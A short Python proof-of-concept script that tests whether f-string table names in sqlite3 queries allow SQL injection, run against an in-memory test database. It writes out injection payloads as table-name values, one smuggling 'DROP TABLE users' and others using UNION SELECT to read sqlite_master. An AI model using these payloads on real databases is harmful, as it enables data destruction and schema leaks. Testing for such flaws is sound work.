import sqlite3
import os

# Create a test DB
conn = sqlite3.connect(':memory:')
cursor = conn.cursor()

# Normal usage
table_name = "users"
cursor.execute(f"CREATE TABLE {table_name} (id INTEGER, name TEXT)")
cursor.execute(f"INSERT INTO {table_name} VALUES (1, 'Alice')")

# The vulnerability pattern
# execute(f"PRAGMA table_info({table})")

# Simulated attack
malicious_table = "users); DROP TABLE users; --"
try:
    # sqlite3.executescript() allows multiple statements, cursor.execute() only allows one.
    # But even with one, if an attacker controls table_name:
    malicious_table_2 = "users) UNION SELECT 1, 'admin', 'pass' FROM sqlite_master; --"
    # Wait, PRAGMA table_info doesn't allow UNION.

    # What about SELECT * FROM {table}?
    malicious_table_3 = "users UNION SELECT 1, sql FROM sqlite_master"
    cursor.execute(f"SELECT * FROM {malicious_table_3}")
    print("VULNERABLE TO SQL INJECTION! Result:", cursor.fetchall())
except Exception as e:
    print("Error:", e)
